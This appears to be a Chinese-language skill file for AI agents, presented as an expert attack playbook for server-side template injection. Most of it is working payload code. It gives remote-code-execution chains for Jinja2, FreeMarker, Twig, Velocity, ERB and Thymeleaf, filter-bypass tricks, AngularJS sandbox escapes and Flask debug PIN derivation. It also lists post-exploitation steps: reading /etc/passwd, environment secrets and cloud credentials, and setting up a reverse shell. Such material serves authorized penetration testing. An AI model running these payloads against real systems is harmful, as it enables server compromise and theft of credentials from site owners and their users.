---
name: ssti-server-side-template-injection
description: >-
  SSTI——模板表达式、服务端渲染、预览功能或模板引擎可能执行攻击者可控内容时用。
category: web
layer: technique
tags: [technique, web, ssti, template, injection]
---

# 技能：服务端模板注入（SSTI）— 专家攻击剧本

> **AI 加载指令**：专家级 SSTI 技术。涵盖多语言检测探针、引擎指纹识别、Jinja2/FreeMarker/Twig/ERB RCE 链、客户端 Angular SSTI 以及绕过技术。基础模型常常遗漏沙箱逃逸的 MRO 链和非 Jinja2 引擎。针对 PHP CMS 模板 eval、Jira SSTI、Confluence OGNL 和 Spring Cloud Gateway SpEL，加载配套文件 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

在使用完整的针对特定引擎的利用之前，可以先加载：

- 首先使用本文件顶部的多语言探针序列进行低噪声指纹识别
- [expression-language-injection](../expression-language-injection/SKILL.md)——当 `${7*7}` 或 `%{7*7}` 在 Java（SpEL/OGNL）中被求值时，这是与模板引擎不同的攻击面

### 扩展场景

当你需要以下内容时，也加载 [SCENARIOS.md](./SCENARIOS.md)：
- Maccms 8.x PHP 模板 `eval`——`vod-search` 中的 `{if-A:phpinfo()}{endif-A}`，用于 webshell 写入的 base64 绕过
- Jira CVE-2019-11581——"Contact Administrators"表单 → Velocity 模板注入 → 命令输出出现在管理员邮件中
- Spring Cloud Gateway SpEL（CVE-2022-22947）——actuator 路由注入，用 `StreamUtils.copyToByteArray` 捕获输出
- Struts2 OGNL S2-045（CVE-2017-5638）——Content-Type 头部 OGNL 注入，用 `_memberAccess` / `OgnlUtil` 清除黑名单
- Confluence OGNL CVE-2021-26084——`createpage-entervariables.action`，使用 `\u0027` Unicode 绕过
- SSTI 与 EL 注入的区分指南
- 更多模板引擎：ASP.NET Razor、Elixir EEx、PHP Smarty/Latte/Blade、JS Pug/Handlebars/Nunjucks/EJS/Lodash + 通用检测 + 盲注 SSTI + Flask PIN 计算

**SCENARIOS.md 参考（§7–§11）：** 关于 Razor、EEx/LEEx/HEEx、PHP 技术栈、JavaScript 模板引擎的扩展 payload 和针对特定引擎的说明，以及通用多语言探针、数学指纹识别、盲注 SSTI（布尔 / 时间 / OOB）和 Flask 调试 PIN 的前置条件，参见 [SCENARIOS.md](./SCENARIOS.md)。本技能在 §13–§15 保留了一份简短清单。

### 引擎 payload 参考

关于扩展的针对特定引擎的指纹识别、payload 矩阵（Jinja2、Twig、Freemarker、Velocity、Pebble、Mako、Slim、Handlebars、Thymeleaf、Smarty、ERB、Jade/Pug）以及盲注 SSTI 检测技术（基于时间、基于 DNS），参见 [ENGINE_PAYLOADS.md](./ENGINE_PAYLOADS.md)。

### 通用检测与盲注 SSTI（指引）

优先使用 §1 和 §13 中的多语言 payload 和数学探针；当你需要更完整的盲测模式和各引擎示例（包括非 Python 技术栈）时，遵循 [SCENARIOS.md](./SCENARIOS.md) §11，并对照本文件 §14 核对技术名称（布尔、时间、OOB、基于错误）。
## 1. 检测 — 多语言探针序列

首要测试：区分 SSTI 与 XSS。发送这些探针，检查**数学运算是否在服务端被求值**：

```
{{7*7}}        → 若返回 49（而不是 {{7*7}}）→ Jinja2 或 Twig
${7*7}         → 若返回 49 → FreeMarker、Velocity 或 Java EL
#{7*7}         → Ruby（字符串中的 ERB 插值）
<#assign x=7*7>${x}  → FreeMarker
@{7*7}         → Thymeleaf
*{7*7}         → Thymeleaf SpEL（*{...}）
```

**Jinja2 与 Twig 的区分**：
```
{{7*'7'}}
→ 7777777  = Jinja2（Python 字符串乘法）
→ 49       = Twig（PHP 数字运算）
```

**安全检测探针**（不做数学运算，只用布尔）：
```
{{''.__class__}}   → 类 'str' = Python/Jinja2
```## 2. 引擎到语言的映射

| 模板引擎 | 语言 | 框架 |
|---|---|---|
| Jinja2 | Python | Flask, FastAPI |
| Django Templates | Python | Django |
| Mako | Python | Pyramid |
| Twig | PHP | Symfony, Laravel |
| Smarty | PHP | 多种 |
| FreeMarker | Java | Spring MVC |
| Velocity | Java | 多种 Java 框架 |
| Pebble | Java | 多种 Java 框架 |
| Thymeleaf | Java | Spring Boot |
| ERB | Ruby | Rails |
| Slim / Haml | Ruby | Rails |
| Jade / Pug | Node.js | Express |
| Handlebars | Node.js | Express |
| Tornado | Python | Tornado |

先从错误信息中确定语言 → 再缩小到具体的模板引擎。
## 3. Jinja2（Python Flask）— RCE 链

### 链 1：通过 `__globals__` 获取 `os` 模块
```python
{{config.__class__.__init__.__globals__["os"].popen("id").read()}}
```

### 链 2：MRO 子类遍历（沙箱逃逸）
```python
# 列出所有子类：
{{"".__class__.__mro__[1].__subclasses__()}}

# 找到 subprocess.Popen 的索引（通常在 258-270 左右，因 Python 版本而异）：
# 在列表中查找 "subprocess.Popen"

# 执行命令（把 [258] 替换为正确的索引）：
{{"".__class__.__mro__[1].__subclasses__()[258]("id", shell=True, stdout=-1).communicate()[0]}}
```

### 链 3：`request` 对象的 globals（当 `config` 被拦截时有效）
```python
{
    {
        request
        | attr("application")
        | attr("\x5f\x5fglobals\x5f\x5f")
        | attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")
        | attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fimport\x5f\x5f")("os")
        | attr("popen")("id")
        | attr("read")()
    }
}
```
（使用十六进制编码来规避 `_` 过滤）

### 链 4：`lipsum` 函数的 globals（Flask 内置）
```python
{{lipsum.__globals__.os.popen("id").read()}}
```

### 链 5：`cycler` 对象
```python
{{cycler.__init__.__globals__.os.popen("id").read()}}
```

### 动态查找正确的 subprocess 索引：
```python
# 在注入中：
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}
    {{loop.index}}
  {% endif %}
{% endfor %}
```## 4. Jinja2 沙箱绕过技术

### 当 `_`（下划线）被拦截时：
```python
# 使用 attr 过滤器 + 十六进制编码：
"" | attr("\x5f\x5fclass\x5f\x5f")

# 通过 request 对象使用 getattr：
request | attr("args") | attr("__class__")
```

### 当 `.`（点号）被拦截时：
```python
# 使用 [] 下标表示法：
""["__class__"]
config["SECRET_KEY"]
```

### 当关键字（class、mro）被拦截时：
在 `attr()` 中使用 hex/unicode：
```python
|attr('\x5f\x5fclass\x5f\x5f')
|attr('\x5f\x5fm\x72\x6F\x5f\x5f')
```

### 当输出编码剥离 HTML 实体时：
使用 `|safe` 过滤器防止自动转义。
## 5. FreeMarker（Java）— RCE

### 通过 freemarker.template.utility.Execute 执行命令
```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

### 通过 ObjectConstructor 的替代方案：
```freemarker  
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ob("java.io.BufferedReader",ob("java.io.InputStreamReader",ob("java.lang.Runtime")?api.exec("id").inputStream))>
${br.readLine()}
```## 6. Twig（PHP）— RCE

```php
// Twig 1.x（沙箱之前）：
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

// Twig 2.x 使用内置功能：
{{['id']|map('system')|join}}

// 通过过滤器 map：
{{app.request.server.all|join(',')}}
```## 7. Velocity（Java）— RCE

```velocity
#set($str=$class.inspect("java.lang.Runtime").method.invoke($class.inspect("java.lang.Runtime").type, null))
#set($run=$str.exec("id"))
#set($out=$run.inputStream)
```

或者更直接地：
```velocity
#set($class=$currentNode.getClass())
#set($rt=$class.forName("java.lang.Runtime"))
#set($proc=$rt.getMethod("exec",$class.forName("java.lang.String")).invoke($rt.getMethod("getRuntime").invoke(null),"id"))
```## 8. ERB（Ruby Rails）— RCE

```ruby
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read %>
<%= File.read('/etc/passwd') %>
```## 9. Thymeleaf（Java Spring）— RCE

Thymeleaf 配合 Spring EL（SpEL）：
```java
// 在 th:text 或 th:fragment 上下文中：
__${T(java.lang.Runtime).getRuntime().exec("id")}__::type

// 片段表达式上下文：
__${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/sh","-c","id"}).getInputStream())}__::type
```## 10. 客户端模板注入（AngularJS）

当 AngularJS 在客户端使用，且用户数据流入模板表达式时：

```javascript
// AngularJS 1.x 沙箱逃逸：
{{constructor.constructor('alert(1)')()}}

// 1.5.x:
{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join;$eval('x=alert(1)');}}

// 1.3.x:
{{{}[{toString:[].join,length:1,0:'__proto__'}].assign=[].join;'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}
```

**检测**：发送 `{{1+1}}`——如果页面显示 `2`，说明 AngularJS 在 DOM 中求值表达式。
## 11. SSTI → 完整 RCE 路径

```
检测到 SSTI → 确定引擎
├── Jinja2 → config.__globals__['os'].popen()
│           或通过子类遍历找到 Popen
├── FreeMarker → freemarker.template.utility.Execute?new()
├── Twig → _self.env.registerUndefinedFilterCallback('exec')
├── Velocity → java.lang.Runtime.exec()
├── ERB → <%= `cmd` %>
├── Thymeleaf → T(java.lang.Runtime).getRuntime().exec()
└── Angular CSTI → constructor.constructor('payload')()
```

**RCE 后的横向移动**：
1. 读取 `/proc/self/environ`——含凭据的环境变量
2. 读取应用配置文件——数据库密码、API key
3. `cat ~/.aws/credentials`——云凭据
4. Reverse shell 持久化
## 12. 常见注入入口点

用户数据进入模板的位置：
- URL 路径：`https://site.com/home?name={{7*7}}`
- 查询参数：`?message=Hello`
- HTML 表单：用户名、简介、内容字段
- 错误页面：`404 Not Found: /PAYLOAD`
- 邮件模板：密码重置邮件中的姓名
- 内联模板渲染：`render_template_string(user_input)`

**最危险**：Flask 中的 `render_template_string()`——整个用户输入被当作模板。
## 13. 通用检测 payload

**多语言探针**，可在许多引擎中触发错误或求值：

```
${{<%[%'"}}%\.
```

用于盲测/错误确认的**数学探针**：

```
{{7*7}}          → 49（Jinja2、Twig、Nunjucks、Handlebars）
${7*7}           → 49（FreeMarker、Velocity、EL、Thymeleaf）
<%= 7*7 %>       → 49（ERB、EJS、EEx）
#{7*7}           → 49（Pug、Ruby 插值）
@(7*7)           → 49（Razor）
{7*7}            → 49（Smarty）
```

**基于错误的引擎指纹**（解析器/堆栈跟踪常常会点明引擎名称）：

```
(1/0).zxy.zxy
```## 14. 盲注 SSTI 技术

- **基于布尔**：比较 `(3*4/2)` 与 `3*)2(/4`——如果前者被求值而后者报错，则很可能存在求值
- **基于时间**：`{{sleep(5)}}` 或引擎特有的等效延迟写法
- **OOB**：当直接输出不可见时，通过模板表达式发起 DNS/HTTP 回调
- **基于错误**：根据真/假条件强制产生不同的错误消息
## 15. Flask PIN 计算

当 Flask **调试模式**（Werkzeug debugger）暴露但**受 PIN 保护**时，PIN 由主机相关的值派生。公开 PIN 计算脚本的典型输入：

1. **`username`**——来自 `/etc/passwd`（运行 Flask 进程的用户）
2. **模块名**——通常是 `flask.app` 或 `Flask`
3. **应用路径**——`app.py` 或真实的主文件名
4. **MAC 地址**——例如 `/sys/class/net/eth0/address`，按 Werkzeug 的预期转换为十进制
5. **Machine ID**——`/etc/machine-id`，或 `/proc/sys/kernel/random/boot_id` 结合 `/proc/self/cgroup` 的第一行，遵循 Werkzeug 的算法
6. **计算 PIN**——使用实现了相同算法的成熟开源 PIN 计算器，输入上述值

> 仅在已获授权测试的系统上使用；获取这些值意味着已拥有前置访问权限或存在额外的信息泄露向量。
